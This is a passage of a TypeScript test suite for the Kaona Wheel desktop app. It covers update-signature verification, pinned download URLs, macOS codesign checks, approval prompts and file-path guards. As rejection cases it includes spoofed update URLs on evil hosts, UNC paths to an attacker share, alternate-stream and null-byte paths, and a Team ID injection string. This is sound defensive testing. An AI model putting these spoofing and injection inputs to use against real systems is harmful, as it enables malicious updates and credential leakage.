    for (const [env, source, token] of [[{ UPDATES_TOKEN: "tout" }, "UPDATES_TOKEN", "tout"], [{ UPDATES_TOKEN_FILE: "/x/token.txt" }, "UPDATES_TOKEN_FILE", "partage"]] as const) {
      const got = pe.resolveUpdatesToken(env, file);
      assert.deepEqual([got.token, got.source], [token, source]);
      assert.ok(got.warning?.includes(source) && got.warning.includes("KAONA_UPDATES_TOKEN_WHEEL") && !got.warning.includes(token), "Jeton commun : avertissement, sans la valeur (" + source + ")");
      assert.ok(pe.describeTarget("wheel", adminTarget, got).join("\n").includes(got.warning!), "Le dry-run montre l'avertissement");
    }
    assert.deepEqual(pe.resolveUpdatesToken({}, { readFile: () => "" }), { token: "", source: "" });
    const secret = "S".repeat(40);
    const said = pe.describeTarget("wheel", adminTarget, { token: secret, source: "KAONA_UPDATES_TOKEN" }).join("\n");
    assert.ok(said.includes("admin.example.com:8443/v1/updates/wheel/") && said.includes("port admin") && !said.includes(secret), "Le dry-run ne montre jamais le jeton");
    assert.match(pe.describeTarget("wheel", pe.resolvePublishTarget(PUBENV), { token: "", source: "" }).join("\n"), /n.accepte plus les envois publics/);
    const MB = 1024 * 1024;
    assert.equal(pe.uploadRoute(160 * MB, adminTarget), "direct", "Port admin : l'installeur Windows (160 Mo) part en direct");
    assert.equal(pe.uploadRoute(160 * MB, pe.resolvePublishTarget(PUBENV)), "host", "Adresse publique : plus de 95 Mo par l’hôte du serveur");
    assert.equal(pe.uploadRoute(1 * MB, pe.resolvePublishTarget(PUBENV)), "direct");
    assert.equal(pe.uploadRoute(1 * MB, adminTarget, { KAONA_UPLOAD_VIA: "host" }), "host");
    assert.equal(pe.isDryRun(["--dry-run"], {}), true);
    assert.equal(pe.isDryRun([], { KAONA_DRY_RUN: "1" }), true);
    assert.equal(pe.isDryRun([], {}), false);

    const present = new Set([
      path.join("/r", "Kaona Wheel_2.7.0_x64-setup.exe"),
      path.join("/r", "mac", "Kaona-Wheel-2.7.0-macOS.zip"),
      path.join("/r", "linux", "kaona-wheel_2.7.0_amd64.deb"),
    ]);
    const found = pr.wheelCandidates({ version: "2.7.0", releaseDir: "/r", exists: (p: string) => present.has(p) });
    assert.deepEqual(
      found.map((c: any) => [c.platform, c.remote]),
      [
        ["windows-x86_64", "KaonaWheel_2.7.0_windows-x86_64.exe"],
        ["darwin-aarch64", "KaonaWheel_2.7.0_darwin-aarch64.zip"],
        ["linux-x86_64-deb", "KaonaWheel_2.7.0_linux-x86_64-deb.deb"],
      ],
      "Noms publiés identiques à ceux du manifeste en ligne"
    );
    assert.deepEqual(pr.wheelCandidates({ version: "2.7.0", releaseDir: "/r", exists: (p: string) => present.has(p), only: ["windows-x86_64"] }).map((c: any) => c.platform), ["windows-x86_64"]);
    assert.deepEqual(pr.wheelCandidates({ version: "2.7.1", releaseDir: "/r", exists: (p: string) => present.has(p) }), [], "Seulement la version du package.json");
    const manifest = pr.buildManifest({ version: "2.7.0", notes: "- a", entries: [{ platform: "windows-x86_64", remote: "KaonaWheel_2.7.0_windows-x86_64.exe", sha256: "a".repeat(64) }], now: new Date(0) });
    assert.deepEqual(manifest, { version: "2.7.0", pub_date: "1970-01-01T00:00:00.000Z", notes: "- a", platforms: { "windows-x86_64": { file: "KaonaWheel_2.7.0_windows-x86_64.exe", signature: "sha256:" + "a".repeat(64) } } });

    const src = fs.readFileSync(path.join(root, "scripts", "publish-release.mjs"), "utf8");
    assert.match(src, /resolvePublishTarget\(env/);
    assert.match(src, /resolveUpdatesToken\(env\)/);
    assert.match(src, /console\.warn\(`⚠ \$\{tokenInfo\.warning\}`\)/, "La vraie publication avertit aussi");
    assert.ok(!/env\.KAONA_API_URL|process\.env\.KAONA_API_URL/.test(src), "Aucune adresse lue à côté du module");
    assert.equal((src.match(/fetch\(`\$\{API_BASE\}\/v1\/updates\/\$\{APP\}/g) || []).length, 2, "Fichiers (+ .sig) et manifeste sur la même adresse");
    assert.match(src, /\/healthz/, "Port admin vérifié avant tout envoi");
    assert.match(src, /"verify", "--release-version"/, "Rien n'est envoyé sans .sig valide");
    logPass("Publication par le port admin : KAONA_API_ADMIN_URL prend tous les envois, KAONA_UPDATES_TOKEN_WHEEL propre à Wheel, jeton commun signalé, jamais de repli silencieux, noms du manifeste en ligne");
  }

  // 4l. Ed25519 signature of updates (electron/update-signature.cjs, updater.cjs, scripts/sign-update.mjs)
  {
    const crypto = await import("node:crypto");
    const { Readable } = await import("node:stream");
    const us = require("../electron/update-signature.cjs");
    const { createUpdaterService } = require("../electron/updater.cjs");
    const { signInstaller, verifyInstaller } = await import("./sign-update.mjs");
    {
      const { readKeyMaterial } = await import("./sign-update.mjs");
      assert.throws(() => readKeyMaterial(undefined, {}), /KAONA_WHEEL_UPDATE_PRIVATE_KEY_FILE[\s\S]*aucun emplacement par défaut/, "Clé absente : arrêt, aucun emplacement par défaut");
      assert.equal(readKeyMaterial(undefined, { KAONA_WHEEL_UPDATE_PRIVATE_KEY: " ab " }), "ab");
      const keyDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-key-"));
      try {
        fs.writeFileSync(path.join(keyDir, "seed.txt"), "cd\n");
        assert.equal(readKeyMaterial(undefined, { KAONA_WHEEL_UPDATE_PRIVATE_KEY_FILE: path.join(keyDir, "seed.txt") }), "cd\n", "Forme _FILE");
        assert.throws(() => readKeyMaterial(undefined, { KAONA_WHEEL_UPDATE_PRIVATE_KEY_FILE: path.join(keyDir, "absent.txt") }), /illisible/);
      } finally {
        fs.rmSync(keyDir, { recursive: true, force: true });
      }
      assert.ok(!/homedir|kaona-secrets/.test(fs.readFileSync(path.join(root, "scripts", "sign-update.mjs"), "utf8")), "Aucune clé lue dans le dossier personnel");
    }

    const { privateKey, publicKey } = crypto.generateKeyPairSync("ed25519");
    const pubHex = publicKey.export({ format: "der", type: "spki" }).subarray(-32).toString("hex");
    const other = crypto.generateKeyPairSync("ed25519");
    const sign = (msg: Buffer, key = privateKey) => crypto.sign(null, msg, key).toString("hex");

    // Message format, parsing, URL.
    const sha = "c".repeat(64);
    assert.equal(us.signedMessage("2.5.10", sha).toString(), `kaona-wheel-update:v2:version:2.5.10:sha256:${sha}`);
    assert.throws(() => us.signedMessage("2.5", sha), "Version x.y.z exigée");
    assert.throws(() => us.signedMessage("2.5.10", "zz"), "Empreinte hexadécimale exigée");
    assert.equal(us.parseSignatureText(" " + "A".repeat(128) + "\n"), "a".repeat(128));
    assert.equal(us.parseSignatureText("a".repeat(127)), null);
    assert.equal(us.signatureUrlFor("https://api.example.com/v1/updates/wheel/files/K_2.exe?x=1#y"), "https://api.example.com/v1/updates/wheel/files/K_2.exe.sig");
    assert.equal(us.isSignatureCheckEnabled(""), false);
    assert.equal(us.isSignatureCheckEnabled(pubHex), true);
    assert.equal(us.UPDATE_PUBLIC_KEY_HEX, "c8a7c653db685cc726c96f31fe07babe3f18496cc2bc57d001874bc354f5389a", "Clé publique de la suite embarquée");
    assert.equal(us.isSignatureCheckEnabled(), true, "Vérification active dans le build");
    assert.ok(us.MAX_SIGNATURE_BYTES <= 4096);

    // Download URLs pinned to kaona-api, wheel/files, HTTPS.
    const okUrl = (u: string) => us.isTrustedUpdateDownloadUrl(new URL(u));
    assert.equal(okUrl("https://api.example.com/v1/updates/wheel/files/KaonaWheel_2.5.10_windows-x86_64.exe"), true);
    assert.equal(okUrl("https://api.example.com/v1/updates/wheel/files/KaonaWheel_2.5.10_windows-x86_64.exe.sig"), true);
    for (const bad of [
      "https://github.com/lucas/kaona-wheel/releases/download/v1/setup.exe",
      "https://objects.githubusercontent.com/x/setup.exe",
      "https://www.example.com/v1/updates/wheel/files/a.exe",
      "https://evil.example.com/v1/updates/wheel/files/a.exe",
      "http://api.example.com/v1/updates/wheel/files/a.exe",
      "https://api.example.com:8443/v1/updates/wheel/files/a.exe",
      "https://u:p@api.example.com/v1/updates/wheel/files/a.exe",
      "https://api.example.com/v1/updates/capture/files/a.exe",
      "https://api.example.com/v1/updates/wheel/manifest",
      "https://api.example.com/v1/updates/wheel/files/..%2Fmanifest",
      "https://api.example.com.evil.com/v1/updates/wheel/files/a.exe",
    ]) assert.equal(okUrl(bad), false, "Refusé : " + bad);
    const mainUpdSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    assert.ok(!/githubusercontent|host === "github\.com"/.test(mainUpdSrc), "Plus d'hôte GitHub accepté pour les mises à jour");
    assert.ok(mainUpdSrc.includes("return isTrustedUpdateDownloadUrl(parsedUrl, SERVICES);"), "isTrustedUpdateHost passe par l'URL épinglée");

    // Signature bound to the version, the SHA-256 and the app.
    const good = sign(us.signedMessage("2.5.10", sha));
    const v = (o: object) => us.verifyUpdateSignature({ publicKeyHex: pubHex, version: "2.5.10", sha256: sha, signatureHex: good, ...o });
    assert.equal(v({}), true);
    assert.equal(v({ version: "2.5.9" }), false, "Rejeu sous une autre version refusé");
    assert.equal(v({ sha256: "d".repeat(64) }), false, "Autre fichier refusé");
    assert.equal(v({ publicKeyHex: other.publicKey.export({ format: "der", type: "spki" }).subarray(-32).toString("hex") }), false, "Autre clé refusée");
    assert.equal(v({ signatureHex: sign(Buffer.from(`kaona-darkroom-update:v2:version:2.5.10:sha256:${sha}`)) }), false, "Paquet signé pour une autre appli refusé");
    assert.equal(v({ publicKeyHex: "" }), false);
    assert.equal(v({ signatureHex: "pas une signature" }), false);

    // Updater, end to end, with a fake HTTPS server.
    const installer = crypto.randomBytes(4096);
    const installerSha = crypto.createHash("sha256").update(installer).digest("hex");
    const base = "https://api.example.com/v1/updates/wheel/files/KaonaWheel_9.0.0_windows-x86_64.exe";
    type MakeOpts = { keyHex: string; sigBody?: string; sigStatus?: number; latest?: string; packaged?: boolean; platform?: string; redirectInstallerTo?: string; mac?: (zip: string) => any };
    const makeUpdater = ({ keyHex, sigBody, sigStatus = 200, latest = "9.0.0", packaged = true, platform = "win32", redirectInstallerTo, mac }: MakeOpts) => {
      const requested: string[] = [];
      let launched = 0;
      const shown: string[] = [];
      const httpsModule = {
        get(url: string, _opts: unknown, cb: (res: any) => void) {
          requested.push(url);
          const isSig = url.endsWith(".sig");
          const redirect = !isSig && !!redirectInstallerTo && url !== redirectInstallerTo;
          const status = redirect ? 302 : isSig ? sigStatus : 200;
          const body = redirect ? Buffer.alloc(0) : isSig ? Buffer.from(sigBody || "") : installer;
          const req: any = { on: () => req, destroy: () => {} };
          setImmediate(() => {
            const res: any = Readable.from([body]);
            res.statusCode = status;
            res.headers = { "content-length": String(body.length), ...(redirect ? { location: redirectInstallerTo } : {}) };
            cb(res);
          });
          return req;
        },
      };
      const upd = createUpdaterService({
        app: { isPackaged: packaged },
        shell: { openPath: async () => void launched++, showItemInFolder: (p: string) => void shown.push(p) },
        platform,
        verifyMacArchive: async (zip: string) => (mac ? mac(zip) : { ok: false, error: "no mac stub" }),
        ROOT_DIR: root,
        APP_BOOT_VERSION: "2.5.9",
        APP_STARTED_AT: "2026-11-26T00:00:00.000Z",
        getDataDir: () => root,
        getLiveState: () => ({}),
        getProcessElevatedSnapshot: () => false,
        getHookProc: () => null,
        getDaemonReady: () => true,
        getIsQuitting: () => true,
        isTrustedUpdateApiHost: () => true,
        isTrustedUpdateHost: (u: URL) => us.isTrustedUpdateDownloadUrl(u),
        resolveUpdateAssetUrl: (u: string) => u,
        formatReleaseChangelog: () => "",
        readLatestAvailableVersion: () => "2.5.9",
        compareSemver: (a: string, b: string) => {
          const pa = a.split(".").map(Number), pb = b.split(".").map(Number);
          for (let i = 0; i < 3; i++) if (pa[i] !== pb[i]) return pa[i] > pb[i] ? 1 : -1;
          return 0;
        },
        broadcast: () => {},
        msgLocale: (fr: string) => fr,
        httpsModule,
        updatePublicKeyHex: keyHex,
      });
      upd.setCachedRemoteReleaseForTest({ latestVersion: latest, downloadUrl: base, sha256: installerSha, size: installer.length });
      return { upd, requested, launched: () => launched, shown };
    };
    const validSig = sign(us.signedMessage("9.0.0", installerSha)) + "\n";

    // Packaged build without a key: fail-closed, nothing downloaded.
    {
      const t = makeUpdater({ keyHex: "" });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.deepEqual(t.requested, [], "Build packagé sans clé : aucune mise à jour");
      assert.equal(t.launched(), 0);
    }
    // Dev run without a key: SHA-256 only, no .sig fetched.
    {
      const t = makeUpdater({ keyHex: "", packaged: false });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, true, JSON.stringify(r));
      assert.equal(r.signatureChecked, false);
      assert.deepEqual(t.requested, [base]);
    }
    // Redirect of the installer to another host: refused, nothing launched.
    {
      const t = makeUpdater({ keyHex: pubHex, sigBody: sign(us.signedMessage("9.0.0", installerSha)), redirectInstallerTo: "https://objects.githubusercontent.com/evil.exe" });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.ok(!t.requested.includes("https://objects.githubusercontent.com/evil.exe"), "Redirection vers GitHub jamais suivie");
      assert.equal(t.launched(), 0);
    }
    // macOS: the .app is shown only once it passes codesign + Team ID; refused otherwise.
    {
      const macBase = base.replace("windows-x86_64.exe", "darwin-aarch64.zip");
      const sigOk = sign(us.signedMessage("9.0.0", installerSha));
      const t = makeUpdater({ keyHex: pubHex, sigBody: sigOk, platform: "darwin", mac: () => ({ ok: false, error: "codesign" }) });
      t.upd.setCachedRemoteReleaseForTest({ downloadUrl: macBase });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.match(r.error, /P5XGV7D886/);
      assert.deepEqual(t.shown, []);
      assert.equal(t.launched(), 0, "Archive non signée Kaonaya : rien ouvert");
      let checkedZip = "";
      const t2 = makeUpdater({ keyHex: pubHex, sigBody: sigOk, platform: "darwin", mac: (zip: string) => ((checkedZip = zip), { ok: true, appPath: "/tmp/v/Kaona Wheel.app" }) });
      t2.upd.setCachedRemoteReleaseForTest({ downloadUrl: macBase });
      const r2 = await t2.upd.downloadAndInstallUpdate();
      assert.equal(r2.ok, true, JSON.stringify(r2));
      assert.ok(checkedZip.endsWith("KaonaWheel_9.0.0_darwin-aarch64.zip"));
      assert.deepEqual(t2.shown, ["/tmp/v/Kaona Wheel.app"], "Seule la copie vérifiée est montrée");
      assert.equal(t2.launched(), 0, "Le zip lui-même n'est jamais ouvert");
    }

    // macOS archive check (electron/mac-update-verify.cjs), with a fake ditto/codesign.
    {
      const mv = require("../electron/mac-update-verify.cjs");
      const req = mv.developerIdRequirement();
      assert.ok(req.startsWith("anchor apple generic") && req.includes('certificate leaf[subject.OU] = "P5XGV7D886"') && req.includes("1.2.840.113635.100.6.1.13"));
      assert.throws(() => mv.developerIdRequirement('X" or true'), "Team ID injecté refusé");
      const tmp = fs.mkdtempSync(path.join(os.tmpdir(), "kw-macv-"));
      const run = async (entries: string[], codesignOk: boolean) => {
        const calls: string[][] = [];
        const r = await mv.verifyMacUpdateArchive(path.join(tmp, "u.zip"), {
          tmpDir: tmp,
          execFileAsync: async (file: string, args: string[]) => {
            calls.push([file, ...args]);
            if (file.endsWith("ditto")) for (const e of entries) fs.mkdirSync(path.join(args[3], e), { recursive: true });
            if (file.endsWith("codesign") && !codesignOk) throw new Error("code object is not signed");
          },
        });
        return { r, calls };
      };
      const good = await run(["Kaona Wheel.app"], true);
      assert.equal(good.r.ok, true);
      const cs = good.calls.find((c) => c[0] === "/usr/bin/codesign")!;
      assert.deepEqual(cs.slice(1, 4), ["--verify", "--deep", "--strict"]);
      assert.equal(cs[4], "-R=" + req);
      assert.ok(cs[5].endsWith("Kaona Wheel.app"));
      const bad = await run(["Kaona Wheel.app"], false);
      assert.equal(bad.r.ok, false);
      const two = await run(["A.app", "B.app"], true);
      assert.equal(two.r.ok, false, "Deux apps dans l'archive : refusé");
      assert.ok(!two.calls.some((c) => c[0] === "/usr/bin/codesign"));
      const extra = await run(["Kaona Wheel.app", "payload"], true);
      assert.equal(extra.r.ok, false, "Fichier en plus dans l'archive : refusé");
      assert.equal((await mv.verifyMacUpdateArchive("/x/u.dmg", { execFileAsync: async () => {} })).ok, false, "Seul un .zip est accepté");
      const left = fs.readdirSync(tmp).filter((n) => n.startsWith("kaona-wheel-verify-"));
      assert.equal(left.length, 1, "Dossiers d'extraction refusés supprimés (seul le bon reste)");
      fs.rmSync(tmp, { recursive: true, force: true });
    }
    // Key embedded, valid signature: installed.
    {
      const t = makeUpdater({ keyHex: pubHex, sigBody: validSig });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, true, JSON.stringify(r));
      assert.equal(r.signatureChecked, true);
      assert.deepEqual(t.requested, [base + ".sig", base], "Signature lue avant l'installeur");
      assert.equal(t.launched(), 1);
    }
    // Key embedded, no signature published: refused before downloading the installer.
    {
      const t = makeUpdater({ keyHex: pubHex, sigStatus: 404 });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.deepEqual(t.requested, [base + ".sig"], "Pas de téléchargement sans signature");
      assert.equal(t.launched(), 0);
    }
    // Key embedded, signature of an older version (replay): refused, nothing launched.
    {
      const t = makeUpdater({ keyHex: pubHex, sigBody: sign(us.signedMessage("2.5.8", installerSha)) });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.match(r.error, /Ed25519/);
      assert.equal(t.launched(), 0);
    }
    // Key embedded, signature from another key: refused.
    {
      const t = makeUpdater({ keyHex: pubHex, sigBody: sign(us.signedMessage("9.0.0", installerSha), other.privateKey) });
      assert.equal((await t.upd.downloadAndInstallUpdate()).ok, false);
      assert.equal(t.launched(), 0);
    }
    // Oversized .sig: refused.
    {
      const t = makeUpdater({ keyHex: pubHex, sigBody: "a".repeat(5000) });
      assert.equal((await t.upd.downloadAndInstallUpdate()).ok, false);
      assert.equal(t.launched(), 0);
    }
    // Same or older version than the installed one: never installed, key or not.
    for (const keyHex of ["", pubHex]) {
      const t = makeUpdater({ keyHex, sigBody: validSig, latest: "2.5.9", packaged: false });
      const r = await t.upd.downloadAndInstallUpdate();
      assert.equal(r.ok, false);
      assert.deepEqual(t.requested, [], "Rien téléchargé pour une version pas plus récente");
    }

    // Signing script: round trip on a real file.
    {
      const dir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-sig-"));
      const file = path.join(dir, "KaonaWheel_9.0.0_windows-x86_64.exe");
      fs.writeFileSync(file, installer);
      signInstaller(file, privateKey, "9.0.0");
      assert.match(fs.readFileSync(file + ".sig", "utf8"), /^[a-f0-9]{128}\n$/);
      assert.equal(verifyInstaller(file, "9.0.0", pubHex), true);
      assert.equal(verifyInstaller(file, "9.0.1", pubHex), false);
      fs.appendFileSync(file, "x");
      assert.equal(verifyInstaller(file, "9.0.0", pubHex), false, "Fichier modifié après signature refusé");
      fs.rmSync(dir, { recursive: true, force: true });
    }
    logPass("Signature Ed25519 des mises à jour (electron/update-signature.cjs) : liée à la version, au fichier et à l'appli, .sig lu avant l'installeur, version plus récente exigée, clé de suite active, refus sans clé, URL épinglée sur kaona-api, codesign + Team ID sur macOS");
  }

  // 4h. Approval store (electron/approval-store.cjs)
  {
    const { createApprovalStore } = require("../electron/approval-store.cjs");
    const guard = require("../electron/config-guard.cjs");
    const tmpDir = fs.mkdtempSync(path.join(os.tmpdir(), "kw-approvals-"));
    try {
      const storePath = path.join(tmpDir, "pending-approvals.json");
      const cli = { type: "open_target", targetKind: "cli", target: "calc.exe" };
      const imported = { profiles: [{ ring1: [{ id: "s1", label: "x", action: cli }] }] };
      let localConfig: any = { profiles: [] };
      let answer = 1; // 1 = "Allow and run"
      let prompts = 0;
      const fakeDialog = {
        showMessageBox: async (..._args: unknown[]) => {
          prompts++;
          return { response: answer };
        },
      };
      const make = () =>
        createApprovalStore({
          getStorePath: () => storePath,
          configGuard: guard,
          getConfig: () => localConfig,
          dialog: fakeDialog,
          msgLocale: (fr: string) => fr,
        });
      const store = make();

      const untrusted = store.listUntrustedSensitive(imported, store.getLocallyTrustedFingerprints());
      assert.equal(untrusted.length, 1, "Commande importée inconnue de l'appareil");
      store.quarantineSensitive(untrusted);
      assert.deepEqual(JSON.parse(fs.readFileSync(storePath, "utf8")), [untrusted[0].fp], "Empreinte enregistrée en local");

      // Imported but pending: not trusted, even once present in the local config.
      localConfig = imported;
      assert.equal(store.getLocallyTrustedFingerprints().has(untrusted[0].fp), false);

      // Refused: not run, still pending. Survives a restart (new store, same file).
      answer = 0;
      const descriptor = guard.describeSensitiveAction(cli);
      assert.equal(await make().ensureSensitiveApproved(descriptor), false, "Refus : action non exécutée");
      answer = 1;
      const restarted = make();
      assert.equal(await restarted.ensureSensitiveApproved(descriptor), true, "Accord : action exécutée");
      const before = prompts;
      assert.equal(await restarted.ensureSensitiveApproved(descriptor), true);
      assert.equal(prompts, before, "Une fois autorisée, plus de question");
      assert.deepEqual(JSON.parse(fs.readFileSync(storePath, "utf8")), []);

      // Non-sensitive actions never prompt.
      assert.equal(await restarted.ensureSensitiveApproved(null), true);

      // Explicit trust at import (the user's own file) releases pending items.
      restarted.quarantineSensitive(untrusted);
      restarted.releaseSensitive(untrusted);
      assert.equal(restarted.getPendingApprovals().size, 0);

      // Import prompt: 0 cancel, 1 ask, 2 trust.
      for (const [resp, choice] of [[0, "cancel"], [1, "ask"], [2, "trust"]] as const) {
        answer = resp;
        assert.equal(await restarted.confirmImportOfSensitive(untrusted, "Importer ?"), choice);
      }
    } finally {
      fs.rmSync(tmpDir, { recursive: true, force: true });
    }
    const mainApprovalSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    assert.ok(mainApprovalSrc.includes("createApprovalStore({"), "main.cjs utilise approval-store.cjs");
    assert.ok(!mainApprovalSrc.includes("approvalPromptsInFlight"), "Plus de copie de l'ancien code dans main.cjs");
    logPass("Approbations (electron/approval-store.cjs) : quarantaine, refus, accord persistant, import");
  }

  // 4m. Chemins des fichiers récents, extraits
  // venus d'ailleurs, mode Administrateur, adresse du partage LAN.
  {
    const fog = require("../electron/file-open-guard.cjs");
    const eg = require("../electron/elevation-guard.cjs");
    const guard = require("../electron/config-guard.cjs");
    const { createApprovalStore } = require("../electron/approval-store.cjs");
    const { pickLanIpv4 } = require("../electron/lan-share.cjs");
    const engine = require("../electron/integrations-engine.cjs");
    const { writeNativeIntegrity } = await import("./build-windows-installer.mjs");

    // ── chemins (file-open-guard.cjs) ──
    for (const p of ["C:\\Users\\u\\Desktop\\a.png", "c:/Users/u/Downloads/b.pdf"]) {
      assert.equal(fog.isLocalAbsolutePath(p, "win32"), true, p);
    }
    for (const p of [
      "\\\\attacker\\share\\x.png",
      "//attacker/share/x.png",
      "\\\\?\\C:\\x.png",
      "\\\\.\\pipe\\x",
      "file:///C:/x.png",
      "https://example.com/x.png",
      "C:x.png",
      "x.png",
      "C:\\x.txt:hidden.exe",
      "C:\\x\0.png",
      "",
    ]) {
      assert.equal(fog.isLocalAbsolutePath(p, "win32"), false, `Chemin refusé (win32) : ${JSON.stringify(p)}`);
    }
    assert.equal(fog.isLocalAbsolutePath("/home/u/Pictures/a.png", "linux"), true);
    for (const p of ["//host/x.png", "smb://host/x.png", "relative/x.png"]) {
      assert.equal(fog.isLocalAbsolutePath(p, "linux"), false, p);
    }
    assert.equal(fog.isLocalAbsolutePath(42 as any, "win32"), false);
    assert.equal(fog.isInsideRoot("C:\\Users\\U\\Desktop\\a.png", "c:\\users\\u\\desktop", "win32"), true, "Comparaison sans casse sous Windows");
    assert.equal(fog.isInsideRoot("C:\\Users\\U\\Desktop2\\a.png", "C:\\Users\\U\\Desktop", "win32"), false, "Dossier voisin au nom proche refusé");
    assert.equal(fog.isInsideRoot("C:\\Users\\U\\Desktop\\..\\AppData\\x.exe", "C:\\Users\\U\\Desktop", "win32"), false, "Remontée par .. refusée");
    assert.equal(fog.isInsideRoot("/home/u/Desktop/a.png", "/home/u/desktop", "linux"), false, "Casse respectée hors Windows");

    // A network path never reaches the disk API (no authentication to another machine).
    const fsCalls: string[] = [];
    const spyFs = {
      realpathSync: (p: string) => (fsCalls.push("realpath:" + p), p),
      statSync: (p: string) => (fsCalls.push("stat:" + p), { isFile: () => true }),
    };
    for (const p of ["\\\\attacker\\share\\x.png", "//attacker/share/x.png"]) {
      assert.equal(fog.resolveAllowedFile(p, ["C:\\Users\\u\\Desktop"], { platform: "win32", fs: spyFs }), null);
      assert.equal(fog.vetCaptureLibraryPath(p, ["C:\\Users\\u\\Desktop"], { platform: "win32", fs: spyFs }), null);
    }
    assert.deepEqual(fsCalls, [], "Chemin réseau refusé avant tout accès disque");

    for (const [file, plan] of [
      ["a.png", "copy_image"], ["a.JPG", "copy_image"], ["a.webp", "copy_image"],
      ["a.gif", "open"], ["a.pdf", "open"], ["a.mp4", "open"], ["a.mp3", "open"],
      ["setup.exe", "reveal"], ["x.png.exe", "reveal"], ["a.lnk", "reveal"], ["a.bat", "reveal"], ["a.ps1", "reveal"],
      ["a.msi", "reveal"], ["a.zip", "reveal"], ["a.html", "reveal"], ["a.svg", "reveal"], ["a.js", "reveal"], ["a", "reveal"],
    ] as const) {
      assert.equal(fog.planRecentFileClick(path.join(os.tmpdir(), file)), plan, `Clic sur ${file} : ${plan}`);
    }

    const home = fs.mkdtempSync(path.join(os.tmpdir(), "kw-recent-"));
    try {
      const roots = fog.recentFileRoots({ home });
      const capDir = path.join(home, "Pictures", "Kaona Capture");
      const dlDir = path.join(home, "Downloads");
      const otherDir = path.join(home, "AppData");
      for (const d of [capDir, dlDir, otherDir]) fs.mkdirSync(d, { recursive: true });
      const shot = path.join(capDir, "Capture 1.png");
      const fakeShot = path.join(capDir, "Capture 2.png.exe");
      const outside = path.join(otherDir, "Capture 3.png");
      const setup = path.join(dlDir, "setup.exe");
      const doc = path.join(dlDir, "doc.pdf");
      for (const f of [shot, fakeShot, outside, setup, doc]) fs.writeFileSync(f, "x");
      assert.ok(roots.captures.some((r: string) => r === capDir), "Dossier Kaona Capture parmi les dossiers autorisés");
      assert.ok(roots.captures.some((r: string) => r === path.join(home, "Desktop")), "Bureau (sortie par défaut de Capture) autorisé");
      assert.deepEqual(roots.downloads, [dlDir]);
      assert.equal(fog.vetCaptureLibraryPath(shot, roots.captures), fs.realpathSync(shot), "Capture dans le dossier de Capture : gardée");
      assert.equal(fog.vetCaptureLibraryPath(fakeShot, roots.captures), null, "Programme déguisé en capture : écarté");
      assert.equal(fog.vetCaptureLibraryPath(outside, roots.captures), null, "Image hors des dossiers de Capture : écartée");
      assert.equal(fog.vetCaptureLibraryPath(path.join(capDir, "absente.png"), roots.captures), null, "Fichier absent : écarté");
      assert.equal(fog.vetCaptureLibraryPath(capDir, roots.captures), null, "Dossier : écarté");
      // A link inside the folder pointing elsewhere is judged by its target.
      const link = path.join(capDir, "lien.png");
      let linked = false;
      try {
        fs.symlinkSync(outside, link, "file");
        linked = true;
      } catch {}
      if (linked) assert.equal(fog.vetCaptureLibraryPath(link, roots.captures), null, "Lien symbolique vers l'extérieur : écarté");

      // Click on a recent-file slice (integrations-engine.cjs), with a fake shell.
      const shellLog: string[] = [];
      const fakeShell = {
        openPath: async (p: string) => (shellLog.push("open:" + p), ""),
        showItemInFolder: (p: string) => shellLog.push("reveal:" + p),
      };
      const click = (filePath: unknown) =>
        engine.executeSelectionAction(
          { type: "selection_action", operation: "copy_recent_file", filePath },
          { shell: fakeShell, recentFileRoots: [...roots.captures, ...roots.downloads], sendToDaemon: () => {}, locale: "fr" }
        );
      assert.deepEqual(await click(setup), { ok: true, revealed: true }, "Programme téléchargé : montré dans son dossier");
      assert.deepEqual(shellLog, ["reveal:" + fs.realpathSync(setup)], "Jamais exécuté");
      shellLog.length = 0;
      assert.deepEqual(await click(doc), { ok: true });
      assert.deepEqual(shellLog, ["open:" + fs.realpathSync(doc)], "PDF ouvert avec son programme");
      shellLog.length = 0;
      for (const bad of [outside, "\\\\attacker\\share\\x.pdf", "//attacker/share/x.pdf", "relatif.pdf", undefined]) {
        assert.deepEqual(await click(bad), { ok: false, error: "file_not_allowed" }, `Refusé : ${String(bad)}`);
      }
      assert.deepEqual(shellLog, [], "Rien d'ouvert ni de montré pour un chemin refusé");
      // Administrator mode: the default program is not started.
      engine.setLaunchGuard(async () => true);
      try {
        assert.deepEqual(await click(doc), { ok: false, blocked: true, reason: "elevated" });
        assert.deepEqual(shellLog, [], "Mode Administrateur : rien d'ouvert");
        engine.setLaunchGuard(async () => {
          throw new Error("whoami indisponible");
        });
        assert.deepEqual(await click(doc), { ok: false, blocked: true, reason: "elevated" }, "Garde en erreur : refus");
      } finally {
        engine.setLaunchGuard(null);
      }
    } finally {
      fs.rmSync(home, { recursive: true, force: true });
    }

    const engineSrc = fs.readFileSync(path.join(root, "electron", "integrations-engine.cjs"), "utf8");
    const mainSrc = fs.readFileSync(path.join(root, "electron", "main.cjs"), "utf8");
    assert.ok(engineSrc.includes("fileOpenGuard.vetCaptureLibraryPath(it.filePath || it.path, captureRoots)"), "Chemins du pont Capture vérifiés avant d'entrer dans la roue");
    assert.ok(!/fs\.existsSync\((?:fp|action\.filePath)\)/.test(engineSrc), "Plus de fs.existsSync sur un chemin non vérifié");

    // ── mode Administrateur (elevation-guard.cjs) ──
    {
      let elevated = false;
      let clock = 1000;
      const notices: string[] = [];
      const lg = eg.createLaunchGuard({
        isElevated: async () => elevated,
        notify: (l: string) => notices.push(l),
        msgLocale: (fr: string) => fr,
        now: () => clock,
      });
      assert.equal(await lg.refuseLaunchWhenElevated(), false, "Processus standard : lancement permis");
      assert.deepEqual(notices, []);
      elevated = true;
      assert.equal(await lg.refuseLaunchWhenElevated(), true, "Processus élevé : lancement refusé");
      assert.equal(await lg.refuseLaunchWhenElevated(), true);
      assert.equal(notices.length, 1, "Un seul message pour deux refus rapprochés");
      assert.match(notices[0], /Mode Administrateur/);
